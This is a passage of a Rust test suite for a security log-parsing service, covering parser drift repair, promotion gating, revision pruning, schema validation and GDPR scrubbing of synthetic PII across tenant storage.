                r#"{{"timestamp":"2026-11-20T16:00:{i:02}Z","client_ip":"10.44.8.{}","method":"POST","host":"api.acme.example","path":"/v2","full_url":"https://api.acme.example/v2","status_code":200,"user_agent":"SDK/3","bytes_out":512,"brand_new_key":"val_{i}"}}"#,
                i + 1
            );
            flap_reg.parse_raw_for_tenant(
                "tenant-flap",
                Some(&v1.parser_name),
                &line,
                now_ms + i as i64 * 100,
                0,
            );
        }
        // Immediate drift repair is blocked by the 3600s promotion flap breaker!
        let flap_out = flap_bridge
            .check_and_repair_drift_for_tenant(&flap_reg, Some("tenant-flap"), &v1.parser_name, None)
            .await
            .unwrap();
        assert!(flap_out.drift_detected);
        assert!(
            !flap_out.repair_attempted,
            "flap breaker MUST suppress immediate re-promotion within min_promote_interval_secs"
        );
        assert!(flap_out
            .blocked_reason
            .as_deref()
            .unwrap_or("")
            .contains("flap-breaker cooldown"));
    }

    #[tokio::test]
    async fn repair_promote_merges_embedded_goldens_for_multibranch_gate4() {
        let reg = ParserRegistry::new();
        let bridge = ForgeAutoSynthesizer::offline();
        let v1_samples = vec![
            r#"{"id":"e1","timestamp":"2026-11-30T20:00:01Z","type":"auth.login","actor":{"id":"u1","type":"user","email":"alice@acme.example","name":"Alice"},"workplace":{"id":"wp1"},"source":{"ip":"203.0.113.10","user_agent":"Mozilla/5.0"},"auth":{"provider":"okta_saml","mfa_verified":true,"outcome":"success"}}"#.to_string(),
            r#"{"id":"e1b","timestamp":"2026-11-30T20:00:02Z","type":"auth.login","actor":{"id":"u2","type":"user","email":"bob@acme.example","name":"Bob"},"workplace":{"id":"wp1"},"source":{"ip":"203.0.113.11","user_agent":"Mozilla/5.0"},"auth":{"provider":"okta_saml","mfa_verified":true,"outcome":"success"}}"#.to_string(),
            r#"{"id":"e2","timestamp":"2026-11-30T20:00:03Z","type":"auth.logout","actor":{"id":"u2","type":"user","email":"bob@acme.example","name":"Bob"},"workplace":{"id":"wp1"},"source":{"ip":"203.0.113.11","user_agent":"Mozilla/5.0"},"auth":{"provider":"okta_saml","mfa_verified":true,"outcome":"success"}}"#.to_string(),
            r#"{"id":"e2b","timestamp":"2026-11-30T20:00:04Z","type":"auth.logout","actor":{"id":"u1","type":"user","email":"alice@acme.example","name":"Alice"},"workplace":{"id":"wp1"},"source":{"ip":"203.0.113.10","user_agent":"Mozilla/5.0"},"auth":{"provider":"okta_saml","mfa_verified":true,"outcome":"success"}}"#.to_string(),
            r#"{"id":"e3","timestamp":"2026-11-30T20:00:05Z","type":"secret.created","actor":{"id":"u1","type":"user","email":"alice@acme.example","name":"Alice"},"workplace":{"id":"wp1"},"project":{"id":"p1"},"config":{"id":"c1","environment":"prod"},"source":{"ip":"203.0.113.10","user_agent":"cli/1.0"}}"#.to_string(),
            r#"{"id":"e3b","timestamp":"2026-11-30T20:00:06Z","type":"secret.created","actor":{"id":"u2","type":"user","email":"bob@acme.example","name":"Bob"},"workplace":{"id":"wp1"},"project":{"id":"p1"},"config":{"id":"c1","environment":"prod"},"source":{"ip":"203.0.113.11","user_agent":"cli/1.0"}}"#.to_string(),
            r#"{"id":"e4","timestamp":"2026-11-30T20:00:07Z","type":"secret.revoked","actor":{"id":"u2","type":"user","email":"bob@acme.example","name":"Bob"},"workplace":{"id":"wp1"},"project":{"id":"p1"},"config":{"id":"c1","environment":"prod"},"source":{"ip":"203.0.113.11","user_agent":"cli/1.0"}}"#.to_string(),
            r#"{"id":"e4b","timestamp":"2026-11-30T20:00:08Z","type":"secret.revoked","actor":{"id":"u1","type":"user","email":"alice@acme.example","name":"Alice"},"workplace":{"id":"wp1"},"project":{"id":"p1"},"config":{"id":"c1","environment":"prod"},"source":{"ip":"203.0.113.10","user_agent":"cli/1.0"}}"#.to_string(),
        ];
        let v1_fp = structural_fingerprint(&v1_samples[0]);
        let v1 = bridge
            .forge_and_hotswap_for_tenant_with_hint(
                &reg,
                "tenant-repair-b4",
                &v1_fp,
                Some("multibranch_acme"),
                &v1_samples,
                None,
            )
            .await
            .unwrap();
        assert!(v1.promoted, "v1 promote failed: {:?}", v1.rejection_reason);

        let drifted_samples = vec![
            r#"{"id":"d1","timestamp":"2026-11-30T20:01:01Z","type":"webhook.created","actor":{"id":"u1","type":"user","email":"alice@acme.example","name":"Alice"},"workplace":{"id":"wp1"},"project":{"id":"p1"},"source":{"ip":"203.0.113.10","user_agent":"cli/2.0"},"webhook":{"id":"wh1","url":"https://hooks.acme.example/v1"}}"#.to_string(),
            r#"{"id":"d1b","timestamp":"2026-11-30T20:01:02Z","type":"webhook.created","actor":{"id":"u2","type":"user","email":"bob@acme.example","name":"Bob"},"workplace":{"id":"wp1"},"project":{"id":"p1"},"source":{"ip":"203.0.113.11","user_agent":"cli/2.0"},"webhook":{"id":"wh2","url":"https://hooks.acme.example/v2"}}"#.to_string(),
            r#"{"id":"d2","timestamp":"2026-11-30T20:01:03Z","type":"webhook.deleted","actor":{"id":"u2","type":"user","email":"bob@acme.example","name":"Bob"},"workplace":{"id":"wp1"},"project":{"id":"p1"},"source":{"ip":"203.0.113.11","user_agent":"cli/2.0"},"webhook":{"id":"wh2","url":"https://hooks.acme.example/v2"}}"#.to_string(),
            r#"{"id":"d2b","timestamp":"2026-11-30T20:01:04Z","type":"webhook.deleted","actor":{"id":"u1","type":"user","email":"alice@acme.example","name":"Alice"},"workplace":{"id":"wp1"},"project":{"id":"p1"},"source":{"ip":"203.0.113.10","user_agent":"cli/2.0"},"webhook":{"id":"wh1","url":"https://hooks.acme.example/v1"}}"#.to_string(),
        ];

        // Mimic Wave 6C B4 PG-first path: repair with promote=false, then promote via
        // promote_parser_yaml_with_options(..., samples = &drifted_samples, is_repair = true).
        let rep = bridge
            .repair_and_maybe_promote_with_options(
                None,
                &reg,
                &v1.parser_yaml,
                &drifted_samples,
                Some("tenant-repair-b4"),
                &[v1_fp],
                Some(&v1.parser_name),
                None,
                false,
                false,
            )
            .await
            .unwrap();
        assert!(
            rep.promotion_allowed,
            "repair should allow promotion; blocked={:?}, errors={:?}",
            rep.blocked_reason, rep.regression_errors
        );
        let repaired_yaml = rep.repaired_yaml.expect("repaired_yaml present");

        let prom = bridge
            .promote_parser_yaml_with_options(
                &reg,
                &repaired_yaml,
                Some("tenant-repair-b4"),
                None,
                &[],
                Some(&v1.parser_name),
                &drifted_samples,
                Some("deterministic-offline"),
                None,
                false,
                true,
            )
            .unwrap();
        assert!(
            prom.promoted,
            "repaired multi-branch parser must pass Gate 4 via merged embedded goldens; rejected={:?}, diags={:?}",
            prom.rejection_reason, prom.diagnostics
        );

        // Both v1 and drifted events must parse into their OCSF classes after v2 hot-swap.
        let now_ms = chrono::Utc::now().timestamp_millis();
        let rec_auth = reg.parse_raw_for_tenant(
            "tenant-repair-b4",
            Some(&v1.parser_name),
            &v1_samples[0],
            now_ms,
            0,
        );
        assert_eq!(rec_auth.class_uid, 3002);
        let rec_wh = reg.parse_raw_for_tenant(
            "tenant-repair-b4",
            Some(&v1.parser_name),
            &drifted_samples[0],
            now_ms,
            0,
        );
        assert_eq!(rec_wh.class_uid, 6003);
    }

    #[test]
    fn ws2_builtin_blocked_repair_cooldown_persists_and_backs_off_exponentially() {
        let tmp = tempfile::tempdir().unwrap();
        let bridge = ForgeAutoSynthesizer::offline();

        // Built-in parser name NOT present in `self.tracked` must STILL receive cooldown tracking.
        assert_eq!(
            bridge.blocked_repair_cooldown_remaining_secs("default", "nano-platform-api_ocsf"),
            None
        );

        bridge.record_drift_blocked_with_dir(
            "default",
            "nano-platform-api_ocsf",
            "offline blind repair blocked".to_string(),
            vec!["OFFLINE_BLIND_BUILTIN_REPAIR_BLOCKED".to_string()],
            Some(tmp.path()),
        );
        let state1 = bridge
            .get_drift_blocked_state("default", "nano-platform-api_ocsf")
            .expect("blocked state recorded");
        assert_eq!(state1.consecutive_failures, 1);
        let rem1 = bridge
            .blocked_repair_cooldown_remaining_secs("default", "nano-platform-api_ocsf")
            .expect("cooldown active after failure 1");
        assert!(rem1 > 0 && rem1 <= bridge.drift_policy.blocked_repair_cooldown_secs);

        // Second consecutive failure doubles backoff exponentially.
        bridge.record_drift_blocked_with_dir(
            "default",
            "nano-platform-api_ocsf",
            "offline blind repair blocked again".to_string(),
            vec!["OFFLINE_BLIND_BUILTIN_REPAIR_BLOCKED".to_string()],
            Some(tmp.path()),
        );
        let state2 = bridge
            .get_drift_blocked_state("default", "nano-platform-api_ocsf")
            .expect("blocked state updated");
        assert_eq!(state2.consecutive_failures, 2);
        let rem2 = bridge
            .blocked_repair_cooldown_remaining_secs("default", "nano-platform-api_ocsf")
            .expect("cooldown active after failure 2");
        assert!(rem2 > bridge.drift_policy.blocked_repair_cooldown_secs);

        // Persisted to disk (.drift_blocked.json) and restored into a brand-new synthesizer!
        let reloaded = ForgeAutoSynthesizer::offline();
        let reg = ParserRegistry::new();
        reloaded
            .load_persisted_auto_parsers(&reg, tmp.path())
            .expect("load persisted");
        let state_reloaded = reloaded
            .get_drift_blocked_state("default", "nano-platform-api_ocsf")
            .expect("blocked state must survive restart");
        assert_eq!(state_reloaded.consecutive_failures, 2);
        assert!(reloaded
            .blocked_repair_cooldown_remaining_secs("default", "nano-platform-api_ocsf")
            .is_some());

        // Clearing removes state cleanly.
        reloaded.clear_drift_blocked("default", "nano-platform-api_ocsf", Some(tmp.path()));
        assert_eq!(
            reloaded.blocked_repair_cooldown_remaining_secs("default", "nano-platform-api_ocsf"),
            None
        );
    }

    #[test]
    fn post_rc1_prune_archived_revisions_enforces_cap_and_monotonic_versions() {
        let tmp = tempfile::tempdir().unwrap();
        let rev_dir = tmp
            .path()
            .join(REVISIONS_SUBDIR)
            .join("default")
            .join("noisy_parser_ocsf");
        fs::create_dir_all(&rev_dir).unwrap();

        for v in 1u64..=15 {
            let meta = ParserRevisionMeta {
                version: v,
                parser_name: "noisy_parser_ocsf".into(),
                source_type: "noisy_parser".into(),
                ocsf_version: "1.10.0".into(),
                tenant_id: "default".into(),
                fingerprints: vec![],
                backend_used: "deterministic".into(),
                created_at_ms: 1_775_000_000_000 + (v as i64) * 1000,
                yaml_bytes: 16,
                yaml_hash: format!("xxh3:{v:016x}"),
                baseline_unmapped_keys: vec![],
                ir: None,
                is_builtin_override: false,
                rollback_from_version: None,
            };
            write_immutable_revision(&rev_dir, v, &format!("name: noisy\n# v{v}\n"), &meta)
                .unwrap();
        }

        let removed = prune_archived_revisions(&rev_dir, 5, 15).unwrap();
        assert_eq!(removed, 10, "must prune the 10 oldest revisions");

        // Oldest v1..=v10 removed (both .yaml and .meta.json), newest v11..=v15 retained.
        for v in 1u64..=10 {
            assert!(!rev_dir.join(format!("v{v}.yaml")).exists());
            assert!(!rev_dir.join(format!("v{v}.meta.json")).exists());
        }
        for v in 11u64..=15 {
            assert!(rev_dir.join(format!("v{v}.yaml")).exists());
            assert!(rev_dir.join(format!("v{v}.meta.json")).exists());
        }
        // Highest version stays monotonic (next revision will be v16, never reusing v1..v10).
        assert_eq!(highest_archived_version(&rev_dir).unwrap(), 15);
        // Zero cap means unlimited (no-op).
        assert_eq!(prune_archived_revisions(&rev_dir, 0, 15).unwrap(), 0);
        assert!(rev_dir.join("v11.yaml").exists());
    }

    #[test]
    fn astra_p1_01_legacy_missing_goldens_is_terminal_rejection_not_infra_err() {
        let synth = ForgeAutoSynthesizer::offline();
        let reg = ParserRegistry::new();
        // Legacy parser YAML with NO embedded `samples:` and NO `ir.golden_samples:`.
        let legacy_yaml = r#"name: legacy_no_goldens_ocsf
ocsf_version: "1.10.0"
match_values: ["legacy_no_goldens"]
parser_vrl: |
  . = {
    "class_uid": 4001, "class_name": "Network Activity",
    "category_uid": 4, "category_name": "Network Activity",
    "activity_id": 1, "activity_name": "Open",
    "type_uid": 400101, "severity_id": 1, "severity": "Informational",
    "status_id": 1, "status": "Success", "time": 1780000000000,
    "message": string!(.message),
    "metadata": { "version": "1.10.0", "uid": uuid_v4(), "product": { "name": "Legacy", "vendor_name": "Acme" } }
  }
"#;
        // Fresh HPA pod PG hydration passes `&[]` external samples!
        let res = synth
            .promote_parser_yaml_with_options(
                &reg,
                legacy_yaml,
                Some("tenant-hpa"),
                None,
                &[],
                Some("legacy_no_goldens"),
                &[],
                None,
                None,
                false,
                false,
            )
            .expect("missing embedded goldens MUST return deterministic Ok(rejected), NEVER Err blocking /readyz");
        assert!(!res.promoted);
        assert!(
            res.rejection_reason
                .as_deref()
                .unwrap_or("")
                .contains("missing_embedded_goldens"),
            "expected deterministic missing_embedded_goldens rejection, got: {:?}",
            res.rejection_reason
        );
    }

    #[test]
    fn astra_p0_09_gdpr_scrub_rewrites_active_yaml_meta_and_archived_revisions() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();

        let pii_email = "alice.gdpr@victim-org.internal";
        let pii_ip = "203.0.113.88";
        let custom_subject = "SUBJECT_HANDLE_998877";
        let dirty_yaml = format!(
            r#"name: gdpr_test_ocsf
ocsf_version: "1.10.0"
match_values: ["gdpr_test"]
samples:
  - raw: '{{"ts":"2026-12-01T00:00:00Z","user":"{pii_email}","ip":"{pii_ip}","tag":"{custom_subject}"}}'
    expect:
      class_uid: 4001
parser_vrl: |
  p = parse_json!(string!(.message))
  . = {{
    "class_uid": 4001, "class_name": "Network Activity",
    "category_uid": 4, "category_name": "Network Activity",
    "activity_id": 1, "activity_name": "Open",
    "type_uid": 400101, "severity_id": 1, "severity": "Informational",
    "status_id": 1, "status": "Success", "time": 1780000000000,
    "message": string!(.message),
    "src_endpoint": {{ "ip": string!(p.ip) }},
    "metadata": {{ "version": "1.10.0", "uid": uuid_v4(), "product": {{ "name": "GDPR", "vendor_name": "Acme" }} }}
  }}
"#
        );
        let dirty_meta = serde_json::json!({
            "version": 1,
            "parser_name": "gdpr_test_ocsf",
            "tenant_id": "tenant-gdpr",
            "ir": {
                "golden_samples": [
                    { "raw": format!(r#"{{"user":"{pii_email}","ip":"{pii_ip}","tag":"{custom_subject}"}}"#), "expect_class_uid": 4001 }
                ]
            }
        });

        // Write active + archived files for `tenant-gdpr` AND an unrelated `tenant-other`.
        for tid in ["tenant-gdpr", "tenant-other"] {
            let active_dir = root.join(tid).join("gdpr_test_ocsf");
            fs::create_dir_all(&active_dir).unwrap();
            fs::write(active_dir.join("parser.yaml"), &dirty_yaml).unwrap();
            fs::write(
                active_dir.join("forge_meta.json"),
                serde_json::to_string_pretty(&dirty_meta).unwrap(),
            )
            .unwrap();

            let rev_dir = root.join(REVISIONS_SUBDIR).join(tid).join("gdpr_test_ocsf");
            fs::create_dir_all(&rev_dir).unwrap();
            fs::write(rev_dir.join("v1.yaml"), &dirty_yaml).unwrap();
            fs::write(
                rev_dir.join("v1.meta.json"),
                serde_json::to_string_pretty(&dirty_meta).unwrap(),
            )
            .unwrap();
        }

        let extra_scrub = |s: &mut String| -> bool {
            if s.contains(custom_subject) {
                *s = s.replace(custom_subject, "REDACTED_GDPR");
                true
            } else {
                false
            }
        };
        let scrubbed_count =
            scrub_auto_parsers_dir_for_gdpr(root, "tenant-gdpr", &extra_scrub)
                .expect("gdpr scrub must succeed");
        assert_eq!(scrubbed_count, 4, "expected active yaml + meta + archived v1 yaml + meta scrubbed");

        // All 4 files under `tenant-gdpr` must be 100% free of raw PII & subject handle!
        for path in [
            root.join("tenant-gdpr/gdpr_test_ocsf/parser.yaml"),
            root.join("tenant-gdpr/gdpr_test_ocsf/forge_meta.json"),
            root.join(REVISIONS_SUBDIR).join("tenant-gdpr/gdpr_test_ocsf/v1.yaml"),
            root.join(REVISIONS_SUBDIR).join("tenant-gdpr/gdpr_test_ocsf/v1.meta.json"),
        ] {
            let content = fs::read_to_string(&path).unwrap();
            assert!(!content.contains(pii_email), "email survived in {:?}", path);
            assert!(!content.contains(pii_ip), "ip survived in {:?}", path);
            assert!(!content.contains(custom_subject), "subject handle survived in {:?}", path);
        }

        // `tenant-other` must be untouched when scrubbing ONLY `tenant-gdpr`!
        let other_yaml = fs::read_to_string(root.join("tenant-other/gdpr_test_ocsf/parser.yaml")).unwrap();
        assert!(other_yaml.contains(custom_subject));
    }

    #[test]
    fn astra_r2_p0_09_and_new_p3_01_gdpr_scrub_flat_staged_drift_blocked_fail_closed_and_recompute_rev_hashes() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        let pii_email = "carol.pii@victim-bank.example";
        let custom_subject = "GDPR_HANDLE_77531";
        let dirty_yaml = format!(
            r#"name: gdpr_rev_ocsf
ocsf_version: "1.10.0"
match_values: ["gdpr_rev"]
samples:
  - raw: '{{"user":"{pii_email}","tag":"{custom_subject}"}}'
    expect:
      class_uid: 4001
parser_vrl: |
  . = {{ "class_uid": 4001, "time": 1780000000000, "message": string!(.message) }}
"#
        );
        let pre_hash = yaml_content_hash(&dirty_yaml);
        let pre_len = dirty_yaml.len();

        // 1. Legacy flat parser directory owned by `tenant-gdpr` via `forge_meta.json`.
        let flat_dir = root.join("legacy_flat_ocsf");
        fs::create_dir_all(&flat_dir).unwrap();
        fs::write(flat_dir.join(PARSER_YAML_FILENAME), &dirty_yaml).unwrap();
        fs::write(
            flat_dir.join(FORGE_META_FILENAME),
            serde_json::to_string_pretty(&serde_json::json!({
                "tenant_id": "tenant-gdpr",
                "parser_name": "legacy_flat_ocsf",
                "verification_json": {
                    "passed": true,
                    "parsed_samples": [{"raw_data": format!("{pii_email} {custom_subject}")}],
                    "errors": [{"message": format!("bad {custom_subject}")}]
                }
            }))
            .unwrap(),
        )
        .unwrap();

        // 2. Staged draft under `.staged/tenant-gdpr/draft_ocsf/`.
        let staged_dir = root.join(STAGED_SUBDIR).join("tenant-gdpr").join("draft_ocsf");
        fs::create_dir_all(&staged_dir).unwrap();
        fs::write(staged_dir.join(PARSER_YAML_FILENAME), &dirty_yaml).unwrap();

        // 3. Archived revision with `v1.meta.json` recording pre-scrub `yaml_bytes`, `yaml_hash`,
        //    `yaml_len`, `yaml_sha256`.
        let rev_dir = root
            .join(REVISIONS_SUBDIR)
            .join("tenant-gdpr")
            .join("gdpr_rev_ocsf");
        fs::create_dir_all(&rev_dir).unwrap();
        fs::write(rev_dir.join("v1.yaml"), &dirty_yaml).unwrap();
        fs::write(
            rev_dir.join("v1.meta.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "version": 1,
                "parser_name": "gdpr_rev_ocsf",
                "tenant_id": "tenant-gdpr",
                "source_type": "gdpr_rev",
                "ocsf_version": "1.10.0",
                "backend_used": "deterministic",
                "archived_at_ms": 1780000000000i64,
                "yaml_bytes": pre_len,
                "yaml_hash": pre_hash,
                "yaml_len": pre_len,
                "yaml_sha256": pre_hash
            }))
            .unwrap(),
        )
        .unwrap();

        // 4. Persisted `.drift_blocked.json` tuple format for BOTH `tenant-gdpr` and `tenant-other`.
        fs::write(
            root.join(DRIFT_BLOCKED_FILENAME),
            serde_json::to_string_pretty(&serde_json::json!([
                [["tenant-gdpr", "gdpr_rev_ocsf"], {
                    "consecutive_failures": 1,
                    "last_blocked_at_ms": 1780000000000i64,
                    "next_retry_after_ms": 1780003600000i64,
                    "reason": format!("drift saw {custom_subject}"),
                    "regression_errors": [format!("err {pii_email} {custom_subject}")]
                }],
                [["tenant-other", "gdpr_rev_ocsf"], {
                    "consecutive_failures": 1,
                    "last_blocked_at_ms": 1780000000000i64,
                    "next_retry_after_ms": 1780003600000i64,
                    "reason": format!("other tenant {custom_subject}"),
                    "regression_errors": []
                }]
            ]))
            .unwrap(),
        )
        .unwrap();

        let scrub = |s: &mut String| -> bool {
            let mut hit = false;
            if s.contains(custom_subject) {
                *s = s.replace(custom_subject, "REDACTED_GDPR");
                hit = true;
            }
            if s.contains(pii_email) {
                *s = s.replace(pii_email, "REDACTED_GDPR");
                hit = true;
            }
            hit
        };
        let count = scrub_auto_parsers_dir_for_gdpr(root, "tenant-gdpr", &scrub)
            .expect("gdpr scrub must succeed");
        assert!(count >= 5, "expected flat yaml+meta, staged yaml, rev yaml+meta, drift_blocked scrubbed; got {count}");

        // Verify zero PII/subject survived in flat, staged, and revision files!
        for path in [
            flat_dir.join(PARSER_YAML_FILENAME),
            flat_dir.join(FORGE_META_FILENAME),
            staged_dir.join(PARSER_YAML_FILENAME),
            rev_dir.join("v1.yaml"),
            rev_dir.join("v1.meta.json"),
        ] {
            let txt = fs::read_to_string(&path).unwrap();
            assert!(!txt.contains(pii_email), "email leaked in {:?}", path);
            assert!(!txt.contains(custom_subject), "subject leaked in {:?}", path);
        }

        // Verify `.drift_blocked.json` scrubbed tenant-gdpr while preserving tenant-other!
        let db_val: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(root.join(DRIFT_BLOCKED_FILENAME)).unwrap())
                .unwrap();
        assert!(!db_val[0][1]["reason"].as_str().unwrap().contains(custom_subject));
        assert!(db_val[1][1]["reason"].as_str().unwrap().contains(custom_subject));

        // NEW-P3-01: Verify `v1.meta.json` `yaml_bytes`/`yaml_hash` match final on-disk `v1.yaml`!
        let post_yaml = fs::read_to_string(rev_dir.join("v1.yaml")).unwrap();
        let post_hash = yaml_content_hash(&post_yaml);
        let post_len = post_yaml.len();
        assert_ne!(post_hash, pre_hash, "scrub must have modified v1.yaml bytes");
        let meta_val: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(rev_dir.join("v1.meta.json")).unwrap())
                .unwrap();
        assert_eq!(meta_val["yaml_bytes"].as_u64(), Some(post_len as u64));
        assert_eq!(meta_val["yaml_hash"].as_str(), Some(post_hash.as_str()));
        assert_eq!(meta_val["yaml_len"].as_u64(), Some(post_len as u64));
        assert_eq!(meta_val["yaml_sha256"].as_str(), Some(post_hash.as_str()));

        // `list_parser_revisions` must agree with post-scrub `(yaml_bytes, yaml_hash)` — AND even
        // if an interrupted scrub left `v1.meta.json` stale, listing must never mix new len + old hash!
        let bridge = ForgeAutoSynthesizer::offline();
        let listed = bridge.list_parser_revisions(root, "tenant-gdpr", "gdpr_rev_ocsf").unwrap();
        assert_eq!(listed.len(), 1);
        assert_eq!(listed[0].yaml_bytes, post_len);
        assert_eq!(listed[0].yaml_hash, post_hash);

        let mut stale_meta = meta_val.clone();
        stale_meta["yaml_hash"] = serde_json::json!(pre_hash);
        fs::write(rev_dir.join("v1.meta.json"), serde_json::to_vec(&stale_meta).unwrap()).unwrap();
        let listed_after_stale =
            bridge.list_parser_revisions(root, "tenant-gdpr", "gdpr_rev_ocsf").unwrap();
        assert_eq!(listed_after_stale[0].yaml_bytes, post_len);
        assert_eq!(
            listed_after_stale[0].yaml_hash, post_hash,
            "NEW-P3-01: listing must recompute hash when on-disk YAML diverges from stale metadata"
        );

        // Fail-closed: malformed JSON metadata in the tenant's revision directory MUST return Err!
        fs::write(rev_dir.join("v2.meta.json"), "{not valid json").unwrap();
        assert!(
            scrub_auto_parsers_dir_for_gdpr(root, "tenant-gdpr", &scrub).is_err(),
            "P0-09: GDPR scrub must fail closed on malformed metadata instead of silently skipping"
        );
    }

    #[test]
    fn astra_r2_p1_01_scalar_match_values_rejected_at_cold_schema_and_precheck() {
        let bad_yaml = r#"
name: scalar_mv_cold_ocsf
match_values: scalar_not_a_list
ocsf_version: "1.10.0"
samples:
  - raw: '{"src_ip":"192.0.2.1","action":"allow","ts":"2026-12-01T00:00:00Z"}'
    expect:
      class_uid: 4001
parser_vrl: |
  . = { "class_uid": 4001, "time": 1780000000000 }
"#;
        let err = validate_cold_parser_yaml_schema(bad_yaml)
            .expect_err("P1-01: scalar match_values must fail typed cold schema check");
        assert!(
            err.to_string().contains("match_values") || err.to_string().contains("sequence"),
            "unexpected schema error: {err}"
        );
        assert!(
            dry_run_cold_promote_yaml(bad_yaml, "tenant-a", None, &[], None, false).is_err(),
            "P1-01: dry_run_cold_promote_yaml must reject scalar match_values before promotion"
        );
    }

    #[test]
    fn astra_r2_p1_09_singular_pg_backfill_still_unions_embedded_golden_fingerprints() {
        let reg = ParserRegistry::new();
        let bridge = ForgeAutoSynthesizer::offline();
        let sample_f1 = r#"{"event_type":"net_conn","timestamp":"2026-12-01T00:00:00Z","src_ip":"192.0.2.10","dst_ip":"198.51.100.1","dst_port":443,"protocol":"tcp","action":"allow"}"#;
        let sample_f2 = r#"{"event_type":"http_req","timestamp":"2026-12-01T00:00:01Z","src_ip":"192.0.2.11","dst_ip":"198.51.100.2","http_method":"GET","http_status":200,"url":"https://portal.example.invalid/login","user_agent":"Mozilla/5.0"}"#;
        let fp1 = structural_fingerprint(sample_f1);
        let fp2 = structural_fingerprint(sample_f2);
        assert_ne!(fp1, fp2);

        // Synthesize a polymorphic parser with BOTH F1 (Network Activity) and F2 (HTTP Activity)
        // embedded in `samples:`!
        let rt = tokio::runtime::Runtime::new().unwrap();
        let engine = ocsf_forge::cegis::ForgeEngine::offline(
            ocsf_forge::cegis::ForgeConfig::default(),
        );
        let art = rt
            .block_on(engine.forge(
                &[sample_f1.to_string(), sample_f2.to_string()],
                Some("dual_shape_vpn"),
            ))
            .expect("deterministic polymorphic forge");
        let parsed_check = ocsf_forge::cegis::parse_parser_yaml(&art.parser_yaml).unwrap();
        let embedded_fps: BTreeSet<String> = parsed_check
            .golden_samples
            .iter()
            .map(|g| structural_fingerprint(&g.raw))
            .collect();
        assert!(
            embedded_fps.contains(&fp1) && embedded_fps.contains(&fp2),
            "polymorphic YAML must embed both F1 and F2 goldens; got {embedded_fps:?}"
        );

        // Hydrate with ONLY singular backfilled `extra_fingerprints = &[fp1]` (simulating Migration 426)!
        let res = bridge
            .promote_parser_yaml_with_options(
                &reg,
                &art.parser_yaml,
                Some("tenant-p109"),
                Some(&fp1),
                std::slice::from_ref(&fp1),
                Some("dual_shape_vpn"),
                &[],
                None,
                None,
                false,
                false,
            )
            .expect("cold promote with singular backfilled fp");
        assert!(res.promoted, "expected promotion to succeed: {:?}", res.rejection_reason);

        // BOTH F1 AND F2 must be bound in tracked status AND live in `ParserRegistry`!
        let tracked = bridge
            .list_tracked_parsers()
            .into_iter()
            .find(|p| p.tenant_id == "tenant-p109" && p.parser_name == res.parser_name)
            .expect("tracked parser present");
        assert!(
            tracked.fingerprints.contains(&fp1) && tracked.fingerprints.contains(&fp2),
            "P1-09: singular PG backfill MUST union embedded golden fingerprints F1 + F2; got {:?}",
            tracked.fingerprints
        );

        let rec1 = reg.parse_raw_for_tenant("tenant-p109", None, sample_f1, 1_780_000_000_000, 1);
        let rec2 = reg.parse_raw_for_tenant("tenant-p109", None, sample_f2, 1_780_000_000_001, 2);
        assert_ne!(rec1.class_uid, 0, "F1 must route live");
        assert_ne!(rec2.class_uid, 0, "P1-09: F2 must NOT drop to quarantine on singular backfill hydration");
    }

    #[tokio::test]
    async fn astra_r2_p1_01_pg_control_plane_sync_scalar_match_values_never_wedges_readyz_and_warm_fresh_converge_to_lkg() {
        let Ok(test_db) = nanosiem_test_db::PgDatabase::create("bridge").await else {
            return;
        };
        let pg_url = test_db.url.clone();
        let pool = sqlx::PgPool::connect(&pg_url)
            .await
            .expect("connect test Postgres");
        sqlx::migrate!("../migrations/postgres").run(&pool).await.expect("apply open migrations");
        let tenant = "tenant-p101-sync";
        let sample = r#"{"timestamp":"2026-12-01T00:00:00Z","src_ip":"192.0.2.55","dst_ip":"198.51.100.55","action":"allow","proto":"tcp"}"#;
        let fp = structural_fingerprint(sample);

        // Synthesize a valid rev 1 YAML.
        let art_v1 = ocsf_forge::cegis::ForgeEngine::offline(
            ocsf_forge::cegis::ForgeConfig::default(),
        )
        .forge(&[sample.to_string()], Some("p101_lkg_feed"))
        .await
        .expect("forge valid v1");
        let parser_name = art_v1.parser_name.clone();

        // Broken rev 2 YAML with scalar `match_values` (legacy malformed row that previously
        // caused serde_yaml deserialization Err -> wedging `/readyz` forever!).
        let broken_scalar_yaml = format!(
            "name: {parser_name}\nmatch_values: scalar_not_sequence\nocsf_version: \"1.10.0\"\n\
             samples:\n  - raw: '{sample}'\n    expect:\n      class_uid: 4001\n\
             parser_vrl: |\n  . = {{ \"class_uid\": 4001 }}\n"
        );

        // Helper to build a fresh `IngestControlPlaneSyncer` backed by `pool`.
        let make_syncer = |node_id: &str, root_dir: &Path| {
            let reg = Arc::new(ParserRegistry::new());
            let hydrated = Arc::new(std::sync::atomic::AtomicBool::new(false));
            let obj_store: Arc<dyn crate::storage::ObjectStore> =
                Arc::new(crate::storage::InMemoryObjectStore::new());
            let seg_cat: Arc<dyn crate::storage::SegmentCatalog> =
                Arc::new(crate::storage::InMemorySegmentCatalog::new());
            let fcfg = crate::storage::MultiVmFlusherConfig::new(node_id, root_dir.join("wal"));
            let flusher = Arc::new(
                crate::storage::MultiVmIngestFlusher::open(fcfg, obj_store, seg_cat).unwrap(),
            );
            let syncer = crate::ingest::control_plane_sync::IngestControlPlaneSyncer::new(
                crate::ingest::control_plane_sync::IngestControlPlaneSyncConfig {
                    node_id: node_id.to_string(),
                    base_url: "http://127.0.0.1:9999".to_string(),
                    boot_id: format!("boot-{node_id}"),
                    pg_pool: pool.clone(),
                    registry: Arc::clone(&reg),
                    dynamic_tokens: Arc::new(crate::ingest::server::DynamicIngestTokenStore::new()),
                    pause_gate: Arc::new(crate::ingest::server::IngestPauseGate::new()),
                    tier0_engine: Arc::new(crate::detection::Tier0DetectionEngine::new()),
                    tier0_ring: Arc::new(crate::detection::Tier0SignalRingBuffer::with_capacity(64)),
                    tier0_breaker: Arc::new(crate::detection::Tier0RuleFloodBreaker::new(100, 64)),
                    forge: Arc::new(ForgeAutoSynthesizer::offline()),
                    forge_control: Arc::new(crate::ingest::forge_control::ForgeControlLedger::in_memory()),
                    pipeline_control: Arc::new(crate::ingest::pipeline_control::PipelineControlStore::new()),
                    vector_native_live: None,
                    otel_store: None,
                    deployed_retention_days: 0,
                    flusher,
                    control_plane_hydrated: Arc::clone(&hydrated),
